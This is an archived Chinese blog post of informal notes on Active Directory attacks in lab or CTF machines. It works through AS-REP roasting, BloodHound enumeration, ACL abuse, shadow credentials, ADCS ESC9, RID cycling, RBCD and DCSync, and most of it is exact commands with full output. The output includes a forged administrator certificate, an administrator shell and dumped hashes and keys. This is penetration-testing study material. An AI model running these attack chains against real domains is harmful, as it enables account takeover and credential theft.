---
title: ad攻击小记
author: Skyarrow
blog_name: Skyarrow's blog
blog_url: https://skyarrow416.github.io/
source_url: https://skyarrow416.github.io/2026/02/18/ad%E6%94%BB%E5%87%BB%E5%B0%8F%E8%AE%B0
published_at: '2026-02-18'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags:
- 杂记
summary: 比较乱，梦到哪句写哪句 不管干什么事，同步域控时间准没错。 AS-REP Roasting攻击12345678910111213141516┌──(root㉿kaada)-[/home/kali/Desktop]└─# impacket-GetNPUsers
  -usersfile users.txt -no-pass...
license: 版权归原作者所有
content_hash: sha256:382a2a6e01a255b742cb2355a878fcaf5b69c7ef9ee590b90b59b481e24fc5e8
---

> **原文标题**：ad攻击小记
> **作者 / 博客**：Skyarrow（[Skyarrow's blog](https://skyarrow416.github.io/)）
> **原文链接**：<https://skyarrow416.github.io/2026/02/18/ad%E6%94%BB%E5%87%BB%E5%B0%8F%E8%AE%B0>
> **发布日期**：2026-02-18 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

比较乱，梦到哪句写哪句

不管干什么事，同步域控时间准没错。

## **AS-REP Roasting攻击**

```crmsh
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-GetNPUsers -usersfile users.txt -no-pass -dc-ip 10.129.231.186 certified.htb/
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User judith.mader doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User management_svc doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User ca_operator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User alexander.huges doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User harry.wilson doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User gregory.cameron doesn't have UF_DONT_REQUIRE_PREAUTH set

impacket-GetNPUsers -usersfile user -dc-ip 192.168.56.126 'SOUPEDECODE.LOCAL/charlie:charlie'
```

## bloodhound-python收集域信息

```pgsql
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# bloodhound-python -c All -u judith.mader -p judith09 -ns 10.129.231.186 -d certified.htb -dc dc01.certified.htb --zip
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
WARNING: Could not find a global catalog server, assuming the primary DC has this role
If this gives errors, either specify a hostname with -gc or disable gc resolution with --disable-autogc
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc01.certified.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.certified.htb
INFO: Found 10 users
INFO: Found 53 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.certified.htb
WARNING: DCE/RPC connection failed: The NETBIOS connection with the remote host timed out.
INFO: Done in 00M 23S
INFO: Compressing output into 20260218072121_bloodhound.zip
```

## nxc的bloodhound模块收集域信息

```brainfuck
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# nxc ldap 10.129.229.17 -u support -p '#00^BlackKnight' --bloodhound --collection All --dns-server 10.129.229.17
```

## rusthound收集域信息

```dns
┌──(root㉿kaada)-[/home/…/Desktop/RustHound/target/release]
└─# ./rusthound --domain BLACKFIELD.local --ldapusername support --ldappassword '#00^BlackKnight'
---------------------------------------------------
Initializing RustHound at 02:45:19 on 06/22/26
Powered by g0h4n from OpenCyber
---------------------------------------------------

[2026-06-22T02:45:19Z INFO  rusthound] Verbosity level: Info
[2026-06-22T02:45:20Z INFO  rusthound::ldap] Connected to BLACKFIELD.LOCAL Active Directory!
[2026-06-22T02:45:20Z INFO  rusthound::ldap] Starting data collection...
[2026-06-22T02:45:22Z INFO  rusthound::ldap] All data collected for NamingContext DC=BLACKFIELD,DC=local
[2026-06-22T02:45:22Z INFO  rusthound::json::parser] Starting the LDAP objects parsing...
[2026-06-22T02:45:22Z INFO  rusthound::json::parser::bh_41] MachineAccountQuota: 10
[2026-06-22T02:45:22Z INFO  rusthound::json::parser] Parsing LDAP objects finished!
[2026-06-22T02:45:22Z INFO  rusthound::json::checker] Starting checker to replace some values...
[2026-06-22T02:45:22Z INFO  rusthound::json::checker] Checking and replacing some values finished!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] 316 users parsed!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] .//20260622024522_blackfield-local_users.json created!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] 60 groups parsed!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] .//20260622024522_blackfield-local_groups.json created!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] 18 computers parsed!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] .//20260622024522_blackfield-local_computers.json created!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] 1 ous parsed!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] .//20260622024522_blackfield-local_ous.json created!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] 1 domains parsed!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] .//20260622024522_blackfield-local_domains.json created!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] 2 gpos parsed!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] .//20260622024522_blackfield-local_gpos.json created!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] 21 containers parsed!
[2026-06-22T02:45:22Z INFO  rusthound::json::maker] .//20260622024522_blackfield-local_containers.json created!

RustHound Enumeration Completed at 02:45:22 on 06/22/26! Happy Graphing!

┌──(root㉿kaada)-[/home/…/Desktop/RustHound/target/release]
└─# ./rusthound --domain BLACKFIELD.local --ldapusername support --ldappassword '#00^BlackKnight' --zip
---------------------------------------------------
Initializing RustHound at 02:47:59 on 06/22/26
Powered by g0h4n from OpenCyber
---------------------------------------------------

[2026-06-22T02:47:59Z INFO  rusthound] Verbosity level: Info
[2026-06-22T02:47:59Z INFO  rusthound::ldap] Connected to BLACKFIELD.LOCAL Active Directory!
[2026-06-22T02:47:59Z INFO  rusthound::ldap] Starting data collection...
[2026-06-22T02:48:28Z INFO  rusthound::ldap] All data collected for NamingContext DC=BLACKFIELD,DC=local
[2026-06-22T02:48:28Z INFO  rusthound::json::parser] Starting the LDAP objects parsing...
[2026-06-22T02:48:28Z INFO  rusthound::json::parser::bh_41] MachineAccountQuota: 10
[2026-06-22T02:48:28Z INFO  rusthound::json::parser] Parsing LDAP objects finished!
[2026-06-22T02:48:28Z INFO  rusthound::json::checker] Starting checker to replace some values...
[2026-06-22T02:48:28Z INFO  rusthound::json::checker] Checking and replacing some values finished!
[2026-06-22T02:48:28Z INFO  rusthound::json::maker] 316 users parsed!
[2026-06-22T02:48:28Z INFO  rusthound::json::maker] 60 groups parsed!
[2026-06-22T02:48:28Z INFO  rusthound::json::maker] 18 computers parsed!
[2026-06-22T02:48:28Z INFO  rusthound::json::maker] 1 ous parsed!
[2026-06-22T02:48:28Z INFO  rusthound::json::maker] 1 domains parsed!
[2026-06-22T02:48:28Z INFO  rusthound::json::maker] 2 gpos parsed!
[2026-06-22T02:48:28Z INFO  rusthound::json::maker] 21 containers parsed!
[2026-06-22T02:48:28Z INFO  rusthound::json::maker] .//20260622024828_blackfield-local_rusthound.zip created!

RustHound Enumeration Completed at 02:48:28 on 06/22/26! Happy Graphing!
```

## 最直接、最自由的 Cypher 查询（生成太阳图）

在 BloodHound CE 界面的 Cypher 查询框（通常在界面顶部或侧边栏的 Explore 模块）中输入以下命令并回车：

```stylus
MATCH (n)-[r]-(m) WHERE n.name =~ '(?i)YUXUAN@XIAORANG.LAB' RETURN n,r,m
```

**语句原理解析：**

- `MATCH (n)-[r]-(m)`：匹配任意节点 `n` 和任意节点 `m` 之间存在的任意方向的关系 `r`。**注意这里连字符 `-` 之间没有箭头 `<` 或 `>`，代表不限制入站还是出站，全都要。**
- `WHERE n.name =~ '(?i)YUXUAN@XIAORANG.LAB'`：指定中心节点 `n` 的名字必须是 YUXUAN（`(?i)` 代表忽略大小写，防止你输入时大小写不匹配搜不到）。
- `RETURN n,r,m`：把这三者（中心节点、关系、关联节点）全部画在图上。

## 成员对组拥有WriteOwner权限

先修改所有者，把组变成自己

```pgsql
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# bloodyAD -d certified.htb -u 'judith.mader' -p 'judith09' --host 10.129.231.186 set owner MANAGEMENT 'judith.mader'
[+] Old owner S-1-5-21-729746778-2675978091-3820388244-512 is now replaced by judith.mader on MANAGEMENT
```

再将自己赋予完全控制权。

```oxygene
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# bloodyAD -d certified.htb -u 'judith.mader' -p 'judith09' --host 10.129.231.186 add genericAll MANAGEMENT 'judith.mader'
[+] judith.mader has now GenericAll on MANAGEMENT

```

将自己加入该组。

```routeros
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# bloodyAD -d certified.htb -u 'judith.mader' -p 'judith09' --host 10.129.231.186 add groupMember MANAGEMENT 'judith.mader'
[+] judith.mader added to MANAGEMENT
```

## 成员（组）对组（成员）拥有GenericWrite权限

修改成员的密码

```bash
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# bloodyAD -d certified.htb -u 'judith.mader' -p 'judith09' --host 10.129.231.186 set password MANAGEMENT_SVC 'Pwned12345!'
```

不过有时候会失败。

定向 AS-REP Roasting

对域控有GenericWrite权限（？？？实战中真有可能吗）

打RBCD

## 影子凭据攻击

> *在获取高权限用户后，通过给目标用户添加Shadow Credential（msDS-KeyCredentialLink属性），结合相关攻击工具获取到.pfx私钥证书文件，之后使用.pfx文件申请目标用户的TGT，进而得到其NTLM Hash。*

在使用影子凭据之前记得先把时间和域控同步

```vim
┌──(root㉿kaada)-[/opt/get_dc_time]
└─# python3 get_dc_time.py -s 10.129.231.186
2026-02-19 03:49:36.000000
Local time set to: 2026-02-19 03:49:36
```

使用pywhisker

```prolog
┌──(root㉿kaada)-[/opt/pywhisker-1.0.0/pywhisker]
└─# python3 pywhisker.py -d "certified.htb" -u "judith.mader" -p "judith09" --target "management_svc" --action "add" --dc-ip 10.129.231.186 --use-ldaps
[*] Searching for the target account
[*] Target user found: CN=management service,CN=Users,DC=certified,DC=htb
[*] Generating certificate
[*] Certificate generated
[*] Generating KeyCredential
[*] KeyCredential generated with DeviceID: 7ba66598-d473-200b-e335-73693201fe6a
[*] Updating the msDS-KeyCredentialLink attribute of management_svc
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[+] Saved PFX (#PKCS12) certificate & key at path: oigNgAOY.pfx
[*] Must be used with password: F7ddKVbzqkaPtLgqVxFX
[*] A TGT can now be obtained with https://github.com/dirkjanm/PKINITtools
```

使用certipy

```prolog
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# certipy-ad shadow auto -u 'judith.mader@certified.htb' -p 'judith09' -account Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Targeting user 'management_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '91c77677-13a9-3225-4533-8a5ec50d7c90'
[*] Adding Key Credential with device ID '91c77677-13a9-3225-4533-8a5ec50d7c90' to the Key Credentials for 'management_svc'
[*] Successfully added Key Credential with device ID '91c77677-13a9-3225-4533-8a5ec50d7c90' to the Key Credentials for 'management_svc'
[*] Authenticating as 'management_svc' with the certificate
[*] Using principal: management_svc@certified.htb
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'management_svc.ccache'
[*] Trying to retrieve NT hash for 'management_svc'
[*] Restoring the old Key Credentials for 'management_svc'
[*] Successfully restored the old Key Credentials for 'management_svc'
[*] NT hash for 'management_svc': a091c1832bcdd4677c28b5a6a1295584
```

## 成员（组）对组（成员）拥有GenericALL权限

同GenericWrite，可尝试修改密码。（这里是用的哈希凭证修改，密码修改同理）

```gams
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# bloodyAD -d certified.htb -u 'management_svc' -p 'aad3b435b51404eeaad3b435b51404ee:a091c1832bcdd4677c28b5a6a1295584' --host 10.129.231.186 set password CA_OPERATOR 'Pwned_CA_123!@#'
[+] Password changed successfully!
```

## No Security Extension - ESC9

使用Certipy查找域相关证书信息

```prolog
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# certipy-ad find -u judith.mader@certified.htb -p judith09 -dc-ip 10.129.231.186
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 15 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'certified-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'certified-DC01-CA'
[*] Checking web enrollment for CA 'certified-DC01-CA' @ 'DC01.certified.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20260219041503_Certipy.txt'
[*] Wrote text output to '20260219041503_Certipy.txt'
[*] Saving JSON output to '20260219041503_Certipy.json'
[*] Wrote JSON output to '20260219041503_Certipy.json'
```

存在`NoSecurityExtension`便可使用ESC9进行攻击

寻找漏洞证书模板。

```yaml
Certificate Authorities
  0
    CA Name                             : certified-DC01-CA
    DNS Name                            : DC01.certified.htb
    Certificate Subject                 : CN=certified-DC01-CA, DC=certified, DC=htb
    Certificate Serial Number           : 36472F2C180FBB9B4983AD4D60CD5A9D
    Certificate Validity Start          : 2024-05-13 15:33:41+00:00
    Certificate Validity End            : 2124-05-13 15:43:41+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : CERTIFIED.HTB\Administrators
      Access Rights
        ManageCa                        : CERTIFIED.HTB\Administrators
                                          CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        ManageCertificates              : CERTIFIED.HTB\Administrators
                                          CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        Enroll                          : CERTIFIED.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : CertifiedAuthentication
    Display Name                        : Certified Authentication
    Certificate Authorities             : certified-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : PublishToDs
                                          AutoEnrollment
                                          NoSecurityExtension
    Extended Key Usage                  : Server Authentication
                                          Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1000 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2024-05-13T15:48:52+00:00
    Template Last Modified              : 2024-05-13T15:55:20+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : CERTIFIED.HTB\operator ca
                                          CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : CERTIFIED.HTB\Administrator
        Full Control Principals         : CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        Write Owner Principals          : CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        Write Dacl Principals           : CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        Write Property Enroll           : CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
    [+] User Enrollable Principals      : CERTIFIED.HTB\operator ca
    [!] Vulnerabilities
      ESC9                              : Template has no security extension.
    [*] Remarks
      ESC9                              : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
```

> 此漏洞的核心在于：对证书模板拥有注册权限的用户（如此处的 ca_operator）可以请求证书，并且由于模板配置不当（缺少必要的安全扩展，如 CT_FLAG_NO_SECURITY_EXTENSION 未设置），攻击者可以通过在证书请求中指定一个备用主体名 (SAN) 来冒充其他用户，例如域管理员。
> ————————————————
> 版权声明：本文为CSDN博主「人衣aoa」的原创文章，遵循CC 4.0 BY-SA版权协议，转载请附上原文出处链接及本声明。
> 原文链接：<https://blog.csdn.net/qq_45203884/article/details/148122349>

使用 `Certipy` 工具将 NT hash (`a091c1832bcdd4677c28b5a6a1295584`) 更新到 `ca_operator` 账户，并修改了该账户的 `userPrincipalName` (UPN) 为 `Administrator`

```n1ql
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# certipy-ad account update -username management_svc@certified.htb -hashes a091c1832bcdd4677c28b5a6a1295584 -user ca_operator -upn Administrator
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_operator':
    userPrincipalName                   : Administrator
[*] Successfully updated 'ca_operator'
```

请求到了一张代表管理员的证书

```pgsql
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# certipy-ad req -u ca_operator@certified.htb -p 'Pwned_CA_123!@#' -ca certified-DC01-CA -template CertifiedAuthentication -debug
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[+] DC host (-dc-host) not specified. Using domain as DC host
[+] Nameserver: None
[+] DC IP: None
[+] DC Host: 'CERTIFIED.HTB'
[+] Target IP: None
[+] Remote Name: 'CERTIFIED.HTB'
[+] Domain: 'CERTIFIED.HTB'
[+] Username: 'CA_OPERATOR'
[+] Trying to resolve 'CERTIFIED.HTB' at '192.168.21.2'
[+] Resolved 'CERTIFIED.HTB' from cache: 10.129.231.186
[+] Generating RSA key
[*] Requesting certificate via RPC
[+] Trying to connect to endpoint: ncacn_np:10.129.231.186[\pipe\cert]
[+] Connected to endpoint: ncacn_np:10.129.231.186[\pipe\cert]
[*] Request ID is 5
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[+] Attempting to write data to 'administrator.pfx'
[+] Data written to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

恢复ca的原始upn

```scss
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# certipy-ad account -username management_svc@certified -hashes :a091c1832bcdd4677c28b5a6a1295584 -dc-ip '10.129.231.186' -upn 'ca_operator@certified.htb' -user 'ca_operator' update

Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_operator':
    userPrincipalName                   : ca_operator@certified.htb
[*] Successfully updated 'ca_operator'

```

使用 `Certipy` 工具，通过 `administrator.pfx` 证书文件以 `administrator@certified.htb` 用户身份进行 Kerberos 认证，并成功获取 TGT 和 NT hash

记得要先对齐域控时间（kerbros的五分钟原则）

```prolog
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# sudo ntpdate 10.129.231.186
2026-02-18 15:30:20.560486 (-0500) -46560.448366 +/- 0.045121 10.129.231.186 s1 no-leap
CLOCK: time stepped by -46560.448366

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# certipy-ad -debug auth -pfx administrator.pfx -username administrator -domain certified.htb -dc-ip 10.129.231.186
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[+] Target name (-target) and DC host (-dc-host) not specified. Using domain '' as target name. This might fail for cross-realm operations
[+] Nameserver: '10.129.231.186'
[+] DC IP: '10.129.231.186'
[+] DC Host: ''
[+] Target IP: '10.129.231.186'
[+] Remote Name: '10.129.231.186'
[+] Domain: ''
[+] Username: 'ADMINISTRATOR'
[*] Certificate identities:
[*]     SAN UPN: 'Administrator'
[*] Using principal: 'administrator@certified.htb'
[*] Trying to get TGT...
[+] Sending AS-REQ to KDC certified.htb (10.129.231.186)
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[+] Attempting to write data to 'administrator.ccache'
[+] Data written to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@certified.htb': aad3b435b51404eeaad3b435b51404ee:0d5b49608bbce1751f708748f67e2d34
```

## lookupsid枚举域用户

> **匿名 LookupSID 枚举**（Anonymous LookupSID Enumeration），也常被称为 **RID 循环/劫持 (RID Cycling)**，是活动目录 (Active Directory) 渗透测试和 CTF 靶机中非常经典且高效的信息收集技术。
>
> 它的核心在于：攻击者在**没有任何有效域凭证**（即没有任何用户名和密码）的情况下，通过建立匿名连接（空会话），利用 Windows 系统的 RPC（远程过程调用）接口，暴力猜测并解析出域内所有的用户名和组名。

```ldif
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-lookupsid anonymous@192.168.21.130
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

Password:
[*] Brute forcing SIDs at 192.168.21.130
[*] StringBinding ncacn_np:192.168.21.130[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-3649830887-1815587496-1699028491
498: NOVICE\Enterprise Read-only Domain Controllers (SidTypeGroup)
500: NOVICE\Administrator (SidTypeUser)
501: NOVICE\Guest (SidTypeUser)
502: NOVICE\krbtgt (SidTypeUser)
512: NOVICE\Domain Admins (SidTypeGroup)
513: NOVICE\Domain Users (SidTypeGroup)
514: NOVICE\Domain Guests (SidTypeGroup)
515: NOVICE\Domain Computers (SidTypeGroup)
516: NOVICE\Domain Controllers (SidTypeGroup)
517: NOVICE\Cert Publishers (SidTypeAlias)
518: NOVICE\Schema Admins (SidTypeGroup)
519: NOVICE\Enterprise Admins (SidTypeGroup)
520: NOVICE\Group Policy Creator Owners (SidTypeGroup)
521: NOVICE\Read-only Domain Controllers (SidTypeGroup)
522: NOVICE\Cloneable Domain Controllers (SidTypeGroup)
525: NOVICE\Protected Users (SidTypeGroup)
526: NOVICE\Key Admins (SidTypeGroup)
527: NOVICE\Enterprise Key Admins (SidTypeGroup)
553: NOVICE\RAS and IAS Servers (SidTypeAlias)
571: NOVICE\Allowed RODC Password Replication Group (SidTypeAlias)
572: NOVICE\Denied RODC Password Replication Group (SidTypeAlias)
1000: NOVICE\DC$ (SidTypeUser)
1101: NOVICE\DnsAdmins (SidTypeAlias)
1102: NOVICE\DnsUpdateProxy (SidTypeGroup)
1104: NOVICE\MrRobot (SidTypeUser)
```

## RBCD（基于资源的约束委派）

第一步：创建机器账户

```pgsql
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-addcomputer novice.com/MrRobot:mrroboto12 -dc-ip 192.168.21.130 -computer-name 'EVILPC$' -computer-pass 'EvilPass123!'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account EVILPC$ with password EvilPass123!.

哈希创建
???(root?kali)-[/home/kali]
??# impacket-addcomputer resourced.local/l.livingstone -dc-ip 192.168.60.175 -hashes :19a3a7550ce8c505c2d46b5e39d6f808 -computer-name 'ATTACK$' -computer-pass 'AttackerPC1!'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account ATTACK$ with password AttackerPC1!.
```

第二步：实施滥用 (写入委派属性)

我们将域控的 `msDS-AllowedToActOnBehalfOfOtherIdentity` 属性修改为刚刚创建的 `EVILPC$`。

“逼迫域控承认：`EVILPC$` 有资格代表任何人来访问我。”

```vim
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-rbcd -delegate-to 'DC$' -delegate-from 'EVILPC$' -dc-ip 192.168.21.130 -action 'write' 'novice.com/MrRobot:mrroboto12'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] EVILPC$ can now impersonate users on DC$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     EVILPC$      (S-1-5-21-3649830887-1815587496-1699028491-2101)

echo "192.168.60.175 RESOURCEDC.resourced.local RESOURCEDC resourced.local" >> /etc/hosts
???(root?kali)-[/home/kali]
??# impacket-rbcd -delegate-to 'RESOURCEDC$' -delegate-from 'ATTACK$' -dc-ip 192.168.60.175 -action 'write' -hashes :19a3a7550ce8c505c2d46b5e39d6f808 'resourced.local/l.livingstone'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] ATTACK$ can now impersonate users on RESOURCEDC$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     ATTACK$      (S-1-5-21-537427935-490066102-1511301751-4101)

```

第三步：伪造高权限票据 (S4U2Self & S4U2Proxy)

使用 `EVILPC$` 的凭证，向域控申请一张**伪造身份为 `Administrator`**（或者任何高权限域管）的服务票据 (Service Ticket)。

```prolog
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-getST -spn 'cifs/DC.novice.com' -impersonate Administrator -dc-ip 192.168.21.130 'novice.com/EVILPC$:EvilPass123!'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_DC.novice.com@NOVICE.COM.ccache

???(root?kali)-[/home/kali]
??# impacket-getST -spn 'cifs/RESOURCEDC.resourced.local' -impersonate Administrator -dc-ip 192.168.60.175 'resourced.local/ATTACK$:AttackerPC1!'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_RESOURCEDC.resourced.local@RESOURCED.LOCAL.ccache
```

```smali
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# ls
20260219050404_bloodhound.zip                       FScan_2.0.1_linux_x32            nc.exe         rustscan               sucrack
Administrator@cifs_DC.novice.com@NOVICE.COM.ccache

???(root?kali)-[/home/kali]
??# export KRB5CCNAME=Administrator@cifs_RESOURCEDC.resourced.local@RESOURCED.LOCAL.ccache

???(root?kali)-[/home/kali]
??# impacket-wmiexec -k -no-pass RESOURCEDC.resourced.local
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>whoami
resourced\administrator

C:\>type c:\users\administrator\desktop\proof.txt
8223c3c0c87c345e13140d976681760d

C:\>
```

第四步：导入票据与 DCSync

用刚刚生成的票据导入环境变量让后续的 Impacket 工具自动使用它进行 Kerberos 认证（不要使用密码）

```routeros
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# export KRB5CCNAME=Administrator@cifs_DC.novice.com@NOVICE.COM.ccache
```

执行DCsync攻击导出所有哈希

```elixir
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-secretsdump -k -no-pass DC.novice.com
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x9aec2145c768b9975d683cbd0b2138e0
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:bbabdc192282668fe5190ab0c5150b34:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
NOVICE\DC$:plain_password_hex:6454fcd3651871f06169975c90882651d512f6bd88eb6513625ba8d99345d3de876754b3e3f9bf58cfc3add6cb05f8bea733d5f0df9f622ab68b3daacf1d255bc441b453050330aab4c548c86c0f9a3c5f537964ae483ac161bbe74145a1dffb6a1859df45b64b02c01bdae24fcb58be1ea2ded8eee4bf0014ee73f5fcd8c3faa0bcc080b4f5233286f4fce1cfffe878b5ee4f79f9215cdf59d0151a0e516894562914031807df1bfd9b9f3df285e3f7b570ecc67d187bc0d982b17ddd307a4288a74854c9916887abd47a42ba7c70b6aa0cde01f8dc240dd556b1f2e5e083ff85022153174300275556b609ee322a19
NOVICE\DC$:aad3b435b51404eeaad3b435b51404ee:59895085a4120299fc9fb7158c5b310d:::
[*] DPAPI_SYSTEM
dpapi_machinekey:0xdead8f737ed36bb82d5a6f44687f0d926e30b276
dpapi_userkey:0xddbacb41fc6cd581597fa5ab3862023b5109d8b5
[*] NL$KM
 0000   48 E8 ED C0 9F C8 D4 BE  37 81 D7 2B D4 B1 87 C1   H.......7..+....
 0010   3C A7 DA 68 3B CF 48 DF  9C 24 64 88 D4 83 8B F0   <..h;.H..$d.....
 0020   CE CA F8 FB 07 C8 07 0A  4A 5A F6 AD 11 DB 87 28   ........JZ.....(
